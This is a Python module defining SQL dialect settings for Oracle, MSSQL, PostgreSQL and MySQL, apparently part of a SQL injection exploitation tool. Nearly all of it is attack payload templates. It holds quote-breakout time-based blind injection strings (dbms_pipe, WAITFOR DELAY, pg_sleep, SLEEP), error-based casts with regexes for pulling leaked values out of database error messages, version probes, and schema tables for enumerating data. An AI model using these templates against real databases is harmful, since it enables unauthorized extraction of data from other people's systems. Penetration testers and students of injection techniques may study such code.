from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Dialect:
    name: str
    concat_tmpl: str
    length: str
    substr: str
    ascii: str
    from_dual: str
    error_expr: str
    comment: str
    time_tmpl: str
    error_cast: str | None
    leak_re: str | None
    version: str | None
    tables_table: str | None
    columns_table: str | None

    def concat(self, *parts: str) -> str:
        it = iter(parts)
        expr = next(it)
        for part in it:
            expr = self.concat_tmpl.format(a=expr, b=part)
        return expr


ORACLE = Dialect(
    name="oracle",
    concat_tmpl="{a}||{b}",
    length="LENGTH",
    substr="SUBSTR",
    ascii="ASCII",
    from_dual=" FROM dual",
    error_expr="TO_CHAR(1/0)",
    comment="--",
    time_tmpl="'||(SELECT CASE WHEN ({cond}) THEN dbms_pipe.receive_message(('a'),{n}) ELSE NULL END FROM dual)",
    error_cast=None,
    leak_re=None,
    version="(SELECT banner FROM v$version WHERE rownum=1)",
    tables_table="all_tables",
    columns_table="all_tab_columns",
)

MSSQL = Dialect(
    name="mssql",
    concat_tmpl="{a}+{b}",
    length="LEN",
    substr="SUBSTRING",
    ascii="ASCII",
    from_dual="",
    error_expr="CAST(1/0 AS VARCHAR)",
    comment="--",
    time_tmpl="';IF ({cond}) WAITFOR DELAY '0:0:{n}'",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r"converting the \w+ value '([^']*)' to data type",
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
)

POSTGRES = Dialect(
    name="postgres",
    concat_tmpl="{a}||{b}",
    length="LENGTH",
    substr="SUBSTR",
    ascii="ASCII",
    from_dual="",
    error_expr="CAST(1/0 AS TEXT)",
    comment="--",
    time_tmpl="';SELECT CASE WHEN ({cond}) THEN pg_sleep({n}) ELSE pg_sleep(0) END",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r'invalid input syntax for type \w+: "([^"]*)"',
    version="version()",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
)

MYSQL = Dialect(
    name="mysql",
    concat_tmpl="CONCAT({a},{b})",
    length="LENGTH",
    substr="SUBSTRING",
    ascii="ASCII",
    from_dual="",
    error_expr="(SELECT 1 UNION SELECT 2)",
    comment="-- ",
    time_tmpl="' AND IF(({cond}),SLEEP({n}),0)",
    error_cast=None,
    leak_re=None,
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
)

BY_NAME = {d.name: d for d in (ORACLE, MSSQL, POSTGRES, MYSQL)}
